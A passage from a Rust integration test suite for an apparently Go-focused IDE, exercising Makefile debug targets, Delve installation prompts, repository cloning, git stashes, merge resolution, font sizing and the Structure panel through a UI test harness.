    assert!(added.starts_with(makefile), "nothing there changes");
    assert!(added.contains("\ndebug: ## Run under the debugger\n"));
    if crate::dap::find_dlv("").is_some() {
        h.debug_until("stop", |h| h.paused_at() == Some(5));
        h.menu(Cmd::Stop);
        h.debug_until("make to finish", |h| !h.tab_busy("debug"));
    }
    // One undoable edit.
    h.ws().editor.open(&path);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.shortcut(Key::Z);
    assert_eq!(h.doc_text(), makefile);
}

#[test]
fn the_make_menu_offers_the_debug_target_and_asks_which_program() {
    let main = "package main\n\nfunc main() {}\n";
    let mut h = undebuggable(
        "offer-which",
        &[
            ("main.go", "package r\n"),
            ("cmd/api/main.go", main),
            ("cmd/seed/main.go", main),
            ("Makefile", "test:\n\tgo test ./...\n"),
        ],
    );
    h.click(&make_menu());
    h.settle();
    h.click("Add “debug” target…");
    h.settle();
    let shows = |h: &Harness, what: &str| {
        let text = |n: &accesskit::Node| n.value().or(n.label()).unwrap_or_default().to_owned();
        h.nodes.iter().any(|(_, n)| text(n).contains(what))
    };
    assert!(shows(&h, "DEBUG_PKG   ?= ./cmd/api"));
    let seed = h.node_with_text("./cmd/seed").expect("a choice");
    h.press_node(seed);
    assert!(shows(&h, "DEBUG_PKG   ?= ./cmd/seed"));
    let tabs = h.ws().terminal.tabs.len();
    h.click("Add");
    let made = fs::read_to_string(h.dir.join("Makefile")).unwrap();
    assert!(made.contains("DEBUG_PKG   ?= ./cmd/seed\n"), "{made}");
    assert_eq!(h.ws().terminal.tabs.len(), tabs, "nothing runs");
    // Now it's there, it isn't offered.
    h.click(&make_menu());
    h.settle();
    assert!(h.has_button("debug"));
    assert!(!h.has_button("Add “debug” target…"));
}

#[test]
fn debugging_without_a_makefile_creates_one() {
    let mut h = undebuggable("offer-create", &[("main.go", DEBUG_MAIN)]);
    h.app.settings.languages.dlv_path = "/no/such/dlv".into();
    h.menu(Cmd::Debug);
    h.settle();
    assert!(!h.dir.join("Makefile").exists(), "asks first");
    h.click("Create and Debug");
    let made = fs::read_to_string(h.dir.join("Makefile")).unwrap();
    assert!(
        made.contains("\nrun: ") && made.contains("\ndebug: "),
        "{made}"
    );
    let active = h.ws().editor.active_path().map(Path::to_path_buf);
    assert_eq!(active, Some(h.dir.join("Makefile")));
}

#[test]
fn other_projects_are_told_what_a_debug_target_is() {
    let mut h = Harness::with_files("offer-none", &[("main.go", "not go\n")]);
    h.menu(Cmd::Debug);
    let toast = h.last_notice().expect("a notification");
    assert!(toast.body.contains("--headless"), "{}", toast.body);
}

#[test]
fn without_delve_it_offers_to_install_it_in_a_terminal() {
    let mut h = go_project("debug-missing");
    h.app.settings.languages.dlv_path = "/no/such/dlv".into();
    // A shell that only repeats what's typed, so nothing gets installed.
    let shell = h.dir.join("echo.sh");
    fs::write(&shell, "#!/bin/sh\necho ready\nexec cat\n").unwrap();
    use std::os::unix::fs::PermissionsExt;
    fs::set_permissions(&shell, fs::Permissions::from_mode(0o755)).unwrap();
    h.app.settings.terminal.shell = shell.to_string_lossy().into_owned();
    h.menu(Cmd::Debug);
    h.settle();
    h.click("Install in Terminal");
    h.until("the command", |h| {
        h.tab_text("Install Delve")
            .contains("go install github.com/go-delve/delve/cmd/dlv@latest")
    });
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Terminal));
}

#[test]
fn terminals_know_where_delve_is() {
    let mut h = go_project("debug-dlv-setting");
    let dlv = h.dir.join("my-dlv");
    fs::write(&dlv, "").unwrap();
    h.app.settings.languages.dlv_path = dlv.to_string_lossy().into_owned();
    h.frame(vec![]);
    h.menu(Cmd::NewTerminal);
    h.until("a prompt", |h| !h.tab_text("Local").trim().is_empty());
    let tab = h.ws().terminal.tabs.last().unwrap();
    assert!(
        tab.spec
            .env
            .contains(&("DLV".into(), dlv.to_string_lossy().into_owned())),
        "{:?}",
        tab.spec.env
    );
}

// ---- Clone Repository and New Project (#69) --------------------------------------

impl Harness {
    /// The Welcome screen with a dialog open, making things in a new folder.
    fn setup(name: &str, button: &str) -> (Self, tempfile::TempDir, std::path::PathBuf) {
        let mut h = Self::new(name);
        h.app.handle(&h.ctx.clone(), Action::CloseProject);
        h.settle();
        let dir = tempfile::tempdir().unwrap();
        let top = dir.path().canonicalize().unwrap();
        h.click(button);
        h.settle();
        h.dialog().folder = top.to_str().unwrap().into();
        h.settle();
        (h, dir, top)
    }

    fn mentions(&self, part: &str) -> bool {
        let shown = |n: &accesskit::Node| n.label().or(n.value()).map(|t| t.contains(part));
        self.nodes.iter().any(|(_, n)| shown(n) == Some(true))
    }

    fn dialog(&mut self) -> &mut crate::panels::new_project::Dialog {
        match &mut self.app.win.screen {
            Screen::Welcome(w) => w.dialog.as_mut().expect("a dialog"),
            Screen::Workspace(_) => panic!("expected Welcome"),
        }
    }
}

#[test]
fn cloning_from_welcome_opens_the_project() {
    let source = crate::git::tests::repo("acky-source-");
    let (mut h, _dir, top) = Harness::setup("welcome-clone", "\u{e278} Clone Repository");
    assert_eq!(h.enabled("Clone"), Some(false));
    // A failure keeps the dialog, with git's words, and leaves nothing.
    // The cursor's in the address: Enter will do.
    h.type_text("/nowhere/app.git");
    h.settle();
    h.key(Key::Enter);
    // The error shows as git prints it; git removes its folder as it exits.
    h.until("the error", |h| {
        h.mentions("does not exist") && !h.dialog().running()
    });
    assert_eq!(fs::read_dir(&top).unwrap().count(), 0);
    h.dialog().address = source.path().to_str().unwrap().into();
    h.dialog().name = "mine".into();
    h.settle();
    h.click("Clone");
    h.until("the project", |h| {
        matches!(h.app.win.screen, Screen::Workspace(_))
    });
    assert_eq!(h.ws().project.path, top.join("mine"));
    assert!(top.join("mine/main.go").is_file());
}

#[test]
fn a_running_clone_can_be_cancelled() {
    let server = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let port = server.local_addr().unwrap().port();
    let (mut h, _dir, top) = Harness::setup("welcome-cancel", "\u{e278} Clone Repository");
    h.dialog().address = format!("git://127.0.0.1:{port}/app");
    h.settle();
    h.click("Clone");
    h.settle();
    assert_eq!(h.enabled("Clone"), Some(false), "one at a time");
    h.key(Key::Escape);
    h.settle();
    assert!(h.dialog().running(), "only Cancel stops it");
    h.click("Cancel");
    h.settle();
    assert!(!h.dialog().running(), "back to the form");
    assert_eq!(fs::read_dir(&top).unwrap().count(), 0);
    h.click("Cancel");
    h.settle();
    assert!(!h.has_button("Clone"), "closed");
}

#[test]
fn a_new_go_project_is_made_and_opened() {
    let (mut h, _dir, top) = Harness::setup("welcome-new", "\u{e3d4} New Project");
    assert_eq!(h.enabled("Create"), Some(false));
    fs::create_dir(top.join("taken")).unwrap();
    h.dialog().name = "taken".into();
    h.settle();
    assert!(h.mentions("already exists"));
    assert_eq!(h.enabled("Create"), Some(false));
    h.dialog().name = "shop".into();
    h.settle();
    let go = h.node_with_text("Go module").unwrap();
    h.press_node(go);
    h.settle();
    h.click("Create");
    h.until("the project", |h| {
        matches!(h.app.win.screen, Screen::Workspace(_))
    });
    assert_eq!(h.ws().project.path, top.join("shop"));
    let module = fs::read_to_string(top.join("shop/go.mod")).unwrap();
    assert!(module.starts_with("module shop\n"), "{module}");
    assert!(top.join("shop/.git").is_dir());
}

// ---- stashes (#65) --------------------------------------------------------------

impl Harness {
    fn stash_tab(&mut self) {
        self.menu(Cmd::ToggleCommit);
        self.settle();
        self.click("Stash");
        self.settle();
    }

    /// Type into the message and tick nothing else, then Stash Changes.
    fn stash(&mut self, message: &str) {
        self.until("something to stash", |h| {
            h.enabled("Stash Changes") == Some(true)
        });
        self.ws().commit.stash.message = message.into();
        self.settle();
        self.click("Stash Changes");
        self.until("the stash", |h| h.has_button(message));
    }
}

#[test]
fn stashing_saves_first_lists_it_and_brings_it_back() {
    let (mut h, _remote, _clone, _other) = commit_project("stash");
    let dir = h.dir.clone();
    fs::write(dir.join("new.txt"), "new\n").unwrap();
    h.ws().editor.open(&dir.join("a.txt"));
    h.settle();
    let i = h.ws().editor.active;
    h.ws().editor.docs[i].replace_ranges(&[(0..1, "unsaved".to_owned())], None);
    h.stash_tab();
    h.until("the list", |h| h.has_text("Nothing stashed"));
    h.until("the unsaved file", |h| h.has_text("Saved first: a.txt"));
    h.ws().commit.stash.untracked = true;
    h.stash("half done");
    let read = |f: &str| fs::read_to_string(dir.join(f)).unwrap();
    assert_eq!(read("a.txt"), "a\n");
    assert_eq!(h.doc_text(), "a\n", "and in its tab");
    assert!(!dir.join("new.txt").exists());
    assert_eq!(h.ws().commit.stash.message, "", "ready for the next");
    // Its files, and a file's diff.
    h.click("half done");
    h.until("its files", |h| {
        h.has_button("M  a.txt") && h.has_button("?  new.txt")
    });
    for (file, label) in [("a.txt", "M  a.txt"), ("new.txt", "?  new.txt")] {
        h.click(label);
        h.until("the diff", |h| {
            let i = h.ws().editor.active;
            let doc = &h.ws().editor.docs[i];
            doc.title().contains(file) && doc.diff().is_some_and(|d| d.change_count() == 1)
        });
    }
    h.click("Pop");
    h.until("it's back", |h| h.has_text("Nothing stashed"));
    assert_eq!(
        (read("a.txt"), read("new.txt")),
        ("unsaved\n".into(), "new\n".into())
    );
    assert_eq!(h.git_out(&["stash", "list"]), "");
}

#[test]
fn dropping_a_stash_asks_first() {
    let (mut h, _remote, _clone, _other) = commit_project("stash-drop");
    fs::write(h.dir.join("a.txt"), "edited\n").unwrap();
    h.stash_tab();
    h.stash("mine");
    h.click("mine");
    h.settle();
    h.click("Drop…");
    h.settle();
    h.settle();
    h.click("Cancel");
    h.settle();
    assert_ne!(h.git_out(&["stash", "list"]), "");
    h.click("Drop…");
    h.settle();
    h.settle();
    h.click("Drop Stash");
    h.until("it's gone", |h| h.has_text("Nothing stashed"));
    assert_eq!(h.git_out(&["stash", "list"]), "");
}

#[test]
fn a_stash_that_conflicts_goes_to_the_resolver_and_is_kept() {
    let (mut h, _remote, _clone, _other) = commit_project("stash-conflict");
    let dir = h.dir.clone();
    fs::write(dir.join("a.txt"), "stashed\n").unwrap();
    h.stash_tab();
    h.stash("clash");
    fs::write(dir.join("a.txt"), "committed\n").unwrap();
    crate::git::tests::git_isolated(&dir, &["commit", "-qam", "second"]);
    h.click("clash");
    h.settle();
    h.ws().notices.said.clear();
    h.click("Apply");
    let toast = h.wait_notice();
    assert!(toast.error && toast.body.contains("a.txt"), "{toast:?}");
    h.until("the conflicts", |h| h.has_button("Resolve…"));
    h.click("Resolve…");
    h.settle();
    assert_eq!(
        h.ws().merge.as_ref().unwrap().sides.theirs,
        "Stashed changes"
    );
    assert!(h.git_out(&["stash", "list"]).contains("clash"));
}

#[test]
fn applying_never_overwrites_an_edited_tab() {
    let (mut h, _remote, _clone, _other) = commit_project("stash-edited");
    let a = h.dir.join("a.txt");
    fs::write(&a, "stashed\n").unwrap();
    h.stash_tab();
    h.stash("older");
    h.ws().editor.open(&a);
    h.settle();
    let i = h.ws().editor.active;
    h.ws().editor.docs[i].replace_ranges(&[(0..1, "typed".to_owned())], None);
    // This line moves the list down.
    h.until("the edited file", |h| h.has_text("Saved first: a.txt"));
    h.settle();
    h.click("older");
    h.settle();
    h.ws().notices.said.clear();
    h.click("Pop");
    let toast = h.wait_notice();
    assert!(toast.error && toast.body.contains("a.txt"), "{toast:?}");
    assert_eq!(h.doc_text(), "typed\n");
    assert!(h.git_out(&["stash", "list"]).contains("older"));
}

// ---- log, conflicts and worktrees (#17) ----------------------------------------

/// A repository where main and feat both change the same two lines (far
/// enough apart to be two hunks).
fn conflict_project(name: &str) -> Harness {
    let g = |dir: &std::path::Path, args: &[&str]| crate::git::tests::git_isolated(dir, args);
    let body = |tag: &str| {
        format!(
            "package main\n\n// {tag}\n\nfunc main() {{}}\n\n// a\n// b\n// c\n// d\n\n// end {tag}\n"
        )
    };
    let mut h = Harness::with_files(name, &[("main.go", &body("base"))]);
    let dir = h.dir.clone();
    g(&dir, &["init", "-q", "-b", "main"]);
    g(&dir, &["add", "."]);
    g(&dir, &["commit", "-qm", "base"]);
    g(&dir, &["switch", "-q", "-c", "feat"]);
    fs::write(dir.join("main.go"), body("feat")).unwrap();
    g(&dir, &["commit", "-qam", "Feature edit"]);
    g(&dir, &["switch", "-q", "main"]);
    fs::write(dir.join("main.go"), body("main")).unwrap();
    g(&dir, &["commit", "-qam", "Main edit"]);
    h.app.reopen(&h.ctx.clone(), dir.clone());
    h.frame(vec![]);
    h.until("the repository", |h| h.ws().git.branch().is_some());
    h
}

#[test]
fn the_log_shows_merges_filters_details_and_diffs() {
    let mut h = conflict_project("log-tool");
    let dir = h.dir.clone();
    // Resolve the conflict outside to get a merge commit in the history.
    let _ = std::process::Command::new("git")
        .args(["-C", dir.to_str().unwrap()])
        // Without a name and email (CI has none), git won't start a merge.
        .args(["-c", "user.name=Test", "-c", "user.email=test@example.com"])
        .args(["merge", "-q", "feat"])
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .output();
    fs::write(dir.join("main.go"), "package main\n").unwrap();
    crate::git::tests::git_isolated(&dir, &["commit", "-qam", "Merge feat"]);
    h.menu(Cmd::ToggleGit);
    h.until("the log", |h| {
        h.ws().git_tool.commits().is_some_and(|c| c.len() == 4)
    });
    let commits = h.ws().git_tool.commits().unwrap();
    assert_eq!(commits[0].subject, "Merge feat");
    assert_eq!(commits[0].parents.len(), 2, "both parents");
    // Filters combine, then clear.
    h.ws().git_tool.filter.branch = Some("feat".into());
    h.ws().git_tool.filter.text = "feature".into();
    h.frame(vec![]);
    h.until("the filtered log", |h| {
        h.ws()
            .git_tool
            .commits()
            .is_some_and(|c| c.len() == 1 && c[0].subject == "Feature edit")
    });
    h.settle();
    h.click("Clear");
    h.until("everything again", |h| {
        h.ws().git_tool.commits().is_some_and(|c| c.len() == 4)
    });
    // Select a commit: its details and files; a file opens the diff.
    h.settle();
    h.click("Main edit");
    h.until("details", |h| h.has_label_text("M  main.go"));
    h.click("M  main.go");
    // The diff loads from git in the background (#46: asserting at once
    // failed under load).
    h.until("the diff viewer", |h| {
        h.ws().editor.docs.iter().any(|d| d.is_diff())
    });
}

#[test]
fn editor_zoom_shortcuts_only_change_editor_size() {
    let mut h = Harness::new("editor-zoom");
    let theme = h.app.settings.theme_mut();
    theme.ui_font_size = 16.0;
    theme.panel_font_size = 12.0;
    theme.editor_font_size = 16.0;
    theme.terminal_font_size = 18.0;
    h.frame(vec![]);
    for (key, expected) in [(Key::Plus, 17.0), (Key::Equals, 18.0), (Key::Minus, 17.0)] {
        h.shortcut(key);
        h.frame(vec![]);
        let theme = h.app.settings.theme();
        assert_eq!(theme.editor_font_size, expected);
        assert_eq!(theme.ui_font_size, 16.0);
        assert_eq!(theme.panel_font_size, 12.0);
        assert_eq!(theme.terminal_font_size, 18.0);
        assert_eq!(h.ctx.zoom_factor(), 1.0);
    }
    h.menu(Cmd::ActualSize);
    assert_eq!(
        h.app.settings.theme().editor_font_size,
        crate::settings::Theme::default().editor_font_size
    );
}

#[test]
fn panel_font_size_is_shared_by_project_structure_and_git() {
    let mut h = conflict_project("panel-font-size");
    fs::write(h.dir.join("panel-size-only.txt"), "").unwrap();
    h.ws().file_tree.refresh();
    h.ws().layout.side = Some(SideTool::Project);
    h.app.settings.theme_mut().ui_font_size = 18.0;
    h.app.settings.theme_mut().editor_font_size = 22.0;
    h.menu(Cmd::ToggleGit);
    h.until("the Git log", |h| h.has_button("Main edit"));

    // Inspect the real painted text, not just the settings model. A row
    // can easily ignore its shiny new setting by using a hard-coded font.
    let painted_size = |h: &mut Harness, text: &str| {
        h.time += 0.1;
        let input = RawInput {
            screen_rect: Some(Rect::from_min_size(pos2(0., 0.), vec2(1200., 800.))),
            time: Some(h.time),
            ..Default::default()
        };
        let out = h.ctx.run_ui(input, |ui| h.app.frame(ui));
        let size = out.shapes.iter().find_map(|s| match &s.shape {
            egui::Shape::Text(t) if t.galley.job.text == text => {
                Some(t.galley.job.sections[0].format.font_id.size)
            }
            _ => None,
        });
        out.drop_without_applying_deltas();
        size.unwrap_or_else(|| panic!("No painted text named {text}"))
    };

    for size in [13.0, 17.0] {
        h.app.settings.theme_mut().panel_font_size = size;
        h.frame(vec![]);
        h.ws().layout.side = Some(SideTool::Project);
        assert_eq!(painted_size(&mut h, "panel-size-only.txt"), size);
        assert_eq!(painted_size(&mut h, "Main edit"), size);
        h.ws().layout.side = Some(SideTool::Structure);
        let entry = crate::outline::outline(crate::highlight::Lang::Go, &h.doc_text())
            .into_iter()
            .find(|entry| entry.what == "function")
            .unwrap();
        assert_eq!(painted_size(&mut h, &entry.name), size);
        let style = h.ctx.global_style();
        assert_eq!(egui::TextStyle::Body.resolve(&style).size, 18.0);
        assert_eq!(egui::TextStyle::Monospace.resolve(&style).size, 22.0);
    }
}

#[test]
fn the_log_stays_on_screen_while_it_reloads() {
    let mut h = conflict_project("log-reload");
    h.menu(Cmd::ToggleGit);
    h.until("the log", |h| {
        h.has_button("Main edit") && h.ws().git_tool.commits().is_some()
    });
    h.click("Main edit");
    h.until("details", |h| h.has_label_text("M  main.go"));
    // Any reason to load again: a filter, or HEAD moving (#46).
    h.ws().git_tool.filter.text = "edit".into();
    let start = std::time::Instant::now();
    loop {
        h.frame(vec![]);
        assert!(h.has_button("Main edit"), "the rows stay");
        assert!(h.has_label_text("M  main.go"), "the details stay");
        if h.ws().git_tool.commits().is_some_and(|c| c.len() == 2) {
            break;
        }
        assert!(start.elapsed() < std::time::Duration::from_secs(10));
    }
}

#[test]
fn a_merge_conflict_is_resolved_in_the_three_pane_tool_and_continued() {
    let mut h = conflict_project("merge-tool");
    let dir = h.dir.clone();
    let file = dir.join("main.go");
    h.ws().git.run(crate::git::Action::Merge("feat".into()));
    let toast = h.wait_notice();
    assert!(toast.error, "the merge stopped with conflicts: {toast:?}");
    h.frame(vec![]);
    assert_eq!(
        h.ws().layout.side,
        Some(SideTool::Commit),
        "conflicts shown"
    );
    assert_eq!(
        h.ws().git.operation(),
        Some(crate::git::conflict::Operation::Merge)
    );
    // Closing the resolver changes nothing.
    h.ws().open_merge(&file);
    let m = h.ws().merge.as_ref().unwrap();
    assert_eq!(m.sides.ours, "Yours (main)");
    assert_eq!(m.sides.theirs, "Theirs (feat)");
    assert_eq!(m.results.len(), 2);
    h.settle();
    h.settle();
    h.click("Cancel");
    assert!(h.ws().merge.is_none());
    assert!(
        fs::read_to_string(&file).unwrap().contains("<<<<<<<"),
        "still in conflict"
    );
    let ctx = h.ctx.clone();
    let _ = ctx;
    // Take theirs for one hunk and yours for the other, edit, apply.
    h.ws().open_merge(&file);
    let m = h.ws().merge.as_mut().unwrap();
    m.take(0, true, false);
    m.take(1, false, true);
    m.results[1] = Some("// end main, edited by hand\n".into());
    h.settle();
    h.settle();
    // Cleared first: on a fast machine git is done within the click.
    h.ws().notices.said.clear();
    h.click("Apply");
    let toast = h.wait_notice();
    assert_eq!(toast.title, "Marked as resolved", "{toast:?}");
    let text = fs::read_to_string(&file).unwrap();
    assert!(
        text.contains("// feat\n") && text.contains("edited by hand") && !text.contains("<<<<"),
        "{text}"
    );
    assert!(
        h.git_out(&["diff", "--name-only", "--diff-filter=U"])
            .is_empty(),
        "git agrees"
    );
    // Nothing in conflict: Continue makes the merge commit.
    h.ws().notices.said.clear();
    h.ws().git.run(crate::git::Action::Continue);
    let toast = h.wait_notice();
    assert!(!toast.error, "{toast:?}");
    assert_eq!(h.ws().git.operation(), None);
    assert_eq!(
        h.git_out(&["log", "-1", "--format=%P"])
            .split_whitespace()
            .count(),
        2
    );
}

#[test]
fn the_branch_popups_git_actions_do_what_the_git_menu_does() {
    let mut h = branch_project("br-actions");
    h.until("the branch", |h| h.ws().git.branch().is_some());
    for keyboard in [false, true] {
        let pick = |h: &mut Harness, label: &str| {
            h.ws().notices.said.clear();
            h.ws().layout.side = None;
            h.ws().layout.bottom = None;
            h.app.handle(&h.ctx.clone(), Action::Branches(None));
            h.until("the branch list", |h| h.ws().git.branches().is_some());
            h.settle();
            if keyboard {
                h.type_text(label.trim_end_matches('…'));
                h.key_with(Key::Enter, Modifiers::NONE);
            } else {
                h.click(label);
            }
            h.frame(vec![]);
            assert_eq!(h.ws().editor.error.take(), None, "{label}");
            assert!(!h.ws().branch_popup.open, "{label} closes the popup");
        };
        pick(&mut h, "Commit…");
        assert_eq!(h.ws().layout.side, Some(SideTool::Commit));
        pick(&mut h, "Push…");
        assert!(h.ws().commit.push.take().is_some(), "the Push dialog");
        pick(&mut h, "New Worktree…");
        assert_eq!(h.ws().layout.bottom, Some(BottomTool::Git));
        assert!(h.ws().git_tool.add.take().is_some(), "asks for a name");
        pick(&mut h, "Update Project…");
        // There's nowhere to update from here; that it tried is enough.
        let toast = h.wait_notice();
        assert!(toast.title.starts_with("Updating the project"), "{toast:?}");
    }
}

#[test]
fn the_index_item_counts_without_saying_when_it_scanned() {
    let mut h = Harness::new("index-item");
    h.until("the index", |h| h.ws().index.shared.read().unwrap().ready);
    let tip = crate::panels::status_bar::index_item(&h.ws().index).tip;
    assert!(tip.ends_with("Templates: 0"), "{tip}");
}

// ---- Structure and Notifications (#68) ----------------------------------

impl Harness {
    /// The Structure panel's rows, top to bottom, and the highlighted one.
    fn structure(&self) -> (Vec<String>, Option<String>) {
        let rows = self.nodes.iter().filter_map(|(_, n)| {
            let (name, what) = n.label()?.rsplit_once(", ")?;
            let on = n.toggled() == Some(accesskit::Toggled::True);
            ["function", "method", "type", "heading", "key"]
                .contains(&what)
                .then(|| (n.bounds().unwrap().y0 as i64, name.to_owned(), on))
        });
        let mut rows: Vec<_> = rows.collect();
        rows.sort();
        let at = rows.iter().find(|r| r.2).map(|r| r.1.clone());
        (rows.into_iter().map(|r| r.1).collect(), at)
    }

    fn has_text(&self, text: &str) -> bool {
        self.nodes
            .iter()
            .any(|(_, n)| n.label() == Some(text) || n.value() == Some(text))
    }
}

#[test]
fn structure_outlines_the_active_file_as_you_type() {
    let go = "package main\n\ntype A struct {\n\tn int\n}\n\nfunc (a *A) Run() {\n\n}\n";
    let files = [
        ("shop.go", go),
        ("notes.md", "# One\n\n## Two\n"),
        ("x.js", "let a\n"),
    ];
    let mut h = Harness::with_files("structure", &files);
    h.shortcut(Key::Num7);
    h.settle();
    assert_eq!(h.ws().layout.side, Some(SideTool::Structure));
    let open = |h: &mut Harness, name: &str| {
        let path = h.dir.join(name);
        h.ws().editor.open(&path);
        h.ws().editor.focus_active();
        h.settle();
    };
    open(&mut h, "shop.go");
    assert_eq!(h.structure(), (vec!["A".into(), "A.Run".into()], None));
    // A click goes there, and it's highlighted.
    h.click("A.Run, method");
    h.settle();
    assert_eq!(h.ws().editor.active_doc().unwrap().cursor.0, 7);
    assert_eq!(h.structure().1.as_deref(), Some("A.Run"));
    // The editor has the keyboard; unsaved edits show at once.
    h.type_line("func b() {}");
    h.settle();
    assert_eq!(h.structure().0, ["A", "b", "A.Run"]);
    open(&mut h, "notes.md");
    assert_eq!(
        h.structure(),
        (vec!["One".into(), "Two".into()], Some("One".into()))
    );
    open(&mut h, "x.js");
    assert!(h.structure().0.is_empty());
    assert!(h.has_text("No structure for JavaScript files"));
    h.ws().editor.docs.clear();
    h.settle();
    assert!(h.has_text("Open a file to see its structure"));
    h.shortcut(Key::Num7);
    assert_eq!(h.ws().layout.side, None);
}

#[test]
fn structure_follows_the_caret_down_a_long_file() {
    let long: String = (0..300).map(|i| format!("func f{i}() {{}}\n")).collect();
    let mut h = Harness::with_files(
        "structure-long",
        &[("long.go", &format!("package p\n{long}"))],
    );
    let path = h.dir.join("long.go");
    h.ws().layout.side = Some(SideTool::Structure);
    h.ws().editor.open(&path);
    h.settle();
    assert!(
        !h.structure().0.contains(&"f250".to_owned()),
        "only what's on screen"
    );
    h.ws().editor.open_at(&path, Some(251));
    for _ in 0..3 {
        h.frame(vec![]);
    }
    assert_eq!(h.structure().1.as_deref(), Some("f250"));
}

#[test]
fn structure_collapses_and_expands_just_the_functions() {
    let go = "package p\n\ntype S struct {\n\tA int\n}\n\nfunc a() {\n\tprintln()\n}\n\nfunc b() {\n\tprintln()\n}\n";
    let mut h = Harness::with_files("structure-fold", &[("f.go", go)]);
    let path = h.dir.join("f.go");
    h.ws().layout.side = Some(SideTool::Structure);
    h.ws().editor.open(&path);
    h.settle();
    h.click("Collapse functions");
    h.frame(vec![]);
    assert_eq!(h.folded(), [6, 10], "a and b, not the struct");
    h.click("Expand functions");
    h.frame(vec![]);
    assert!(h.folded().is_empty());
}

#[test]
fn the_activity_window_opens_from_the_status_bar() {
    let mut h = Harness::new("activity-window");
    h.settle();
    assert!(!h.has_button("Notifications"), "the bell has gone");
    // A success opens nothing; a failure opens Activity, which closes
    // again by itself.
    h.ws()
        .notices
        .log_only(crate::activity::Kind::Git, "Fetched zebra-7", "");
    h.settle();
    assert!(!h.has_button("Hide Activity"), "nothing pops up");
    h.ws().notices.error("Update failed zebra-7", "no network");
    h.settle();
    h.settle();
    assert!(h.has_button("Hide Activity"), "a failure opens it");
    assert!(h.has_text("Update failed zebra-7: no network"));
    h.time += crate::panels::activity::FAILURE_SECS;
    h.settle();
    h.settle();
    assert!(!h.has_button("Hide Activity"), "and it closes by itself");
    // The log is shared by tests running at once, so the icon's name may
    // say there's something to see.
    let icon = [
        "Activity",
        "Activity: something to look at",
        "Activity: something failed",
    ]
    .into_iter()
    .find(|l| h.has_button(l))
    .expect("the Activity icon");
    h.click(icon);
    h.settle();
    h.settle();
    // Opened by you, it stays.
    h.time += crate::panels::activity::FAILURE_SECS * 2.0;
    h.settle();
    assert!(h.has_text("Fetched zebra-7"));
    assert!(h.has_text("Update failed zebra-7: no network"));
    assert!(h.has_button("Hide Activity"));
    h.click("Collapse");
    h.settle();
    assert!(!h.has_text("Fetched zebra-7"), "only the newest line shows");
    h.click("Expand");
    h.click("Close");
    h.settle();
    assert!(!h.has_button("Hide Activity"));
}

// ---- Git in the Project menu (#66) ---------------------------------------

impl Harness {
    /// Project › `name` › Git › `item`.
    fn tree_git(&mut self, name: &str, item: &str) {
        self.tree_menu(name);
        self.git_submenu();
        self.settle();
        self.until("the menu to know", |h| h.enabled(item).is_some());
        self.click(item);
        self.settle();
    }

    /// Open the Project menu's Git submenu (the Git tool's tab has the same
    /// name, so find the one under Delete Permanently…).
    fn git_submenu(&mut self) {
        let above = self.button("Delete Permanently…").expect("the menu");
        let bounds = |n: &accesskit::Node| n.bounds().unwrap();
        let find = |id| &self.nodes.iter().find(|(n, _)| *n == id).unwrap().1;
        let above = bounds(find(above));
        let pos = self
            .nodes
            .iter()
            .filter(|(_, n)| n.role() == accesskit::Role::Button)
            .filter(|(_, n)| {
                n.label()
                    .or(n.value())
                    .is_some_and(|l| l.starts_with("Git"))
            })
            .map(|(_, n)| bounds(n))
            .find(|b| (b.x0 - above.x0).abs() < 2.0 && (b.y0 - above.y1).abs() < 30.0)
            .map(|b| pos2(b.x0 as f32 + 20.0, ((b.y0 + b.y1) / 2.0) as f32))
            .expect("Git in the menu");
        self.mouse(pos, egui::PointerButton::Primary, 1);
        self.settle();
    }

    fn enabled(&self, label: &str) -> Option<bool> {
        let id = self.button(label)?;
        let (_, node) = self.nodes.iter().find(|(n, _)| *n == id)?;
        Some(!node.is_disabled())
    }
}

#[test]
fn rolling_back_a_file_asks_then_can_be_undone_in_its_tab() {
    let mut h = repo_project("tree-rollback");
    let main = h.dir.join("main.go");
    h.edit("\"one\"", "\"ONE\"");
    h.ws().editor.save_active();
    h.edit("\"three\"", "\"THREE\"");
    let unsaved = h.doc_text();
    let on_disk = h.file();
    h.tree_menu("main.go");
    h.git_submenu();
    h.until("Rollback to be offered", |h| {
        h.enabled("Rollback Changes…") == Some(true)
    });
    h.click("Rollback Changes…");
    h.until("the question", |h| h.has_button("Rollback"));
    assert!(
        h.ws()
            .rollback
            .as_ref()
            .unwrap()
            .names()
            .contains(&"main.go".to_owned())
    );
    // Cancel changes nothing.
    h.click("Cancel");
    assert!(h.ws().rollback.is_none());
    assert_eq!((h.file(), h.doc_text()), (on_disk, unsaved.clone()));
    h.tree_git("main.go", "Rollback Changes…");
    h.until("the question", |h| h.has_button("Rollback"));
    h.click("Rollback");
    h.until("the rollback", |h| {
        h.file() == COMMITTED && h.doc_text() == COMMITTED
    });
    h.until("a toast", |h| !h.ws().notices.said.is_empty());
    assert_eq!(h.ws().notices.said[0].title, "Rolled back main.go");
    assert!(!h.ws().editor.doc_at(&main).unwrap().is_dirty());
    // One undo brings everything back, unsaved edits too.
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.shortcut(Key::Z);
    assert_eq!(h.doc_text(), unsaved);
}

#[test]
fn a_clean_tab_can_undo_a_rollback_even_if_the_disk_is_checked_first() {
    let mut h = repo_project("tree-rollback-clean");
    h.edit("\"one\"", "\"ONE\"");
    h.ws().editor.save_active();
    let saved = h.doc_text();
    h.tree_menu("main.go");
    h.git_submenu();
    h.until("Rollback to be offered", |h| {
        h.enabled("Rollback Changes…") == Some(true)
    });
    h.click("Rollback Changes…");
    h.until("the question", |h| h.has_button("Rollback"));
    h.click("Rollback");
    // Git finishes between two frames, and the next one checks the disk.
    let start = std::time::Instant::now();
    while h.ws().git.busy().is_some() {
        assert!(start.elapsed().as_secs() < 30);
        std::thread::sleep(std::time::Duration::from_millis(5));
    }
    h.ws().last_disk_check = -100.0;
    h.settle();
    h.until("the rollback", |h| h.doc_text() == COMMITTED);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.shortcut(Key::Z);
    assert_eq!(h.doc_text(), saved);
}

#[test]
fn rollback_is_greyed_out_where_there_is_nothing_to_roll_back() {
    let mut h = repo_project("tree-rollback-none");
    let dir = h.dir.clone();
    fs::write(dir.join(".gitignore"), "ignored.txt\n").unwrap();
    fs::write(dir.join("ignored.txt"), "x\n").unwrap();
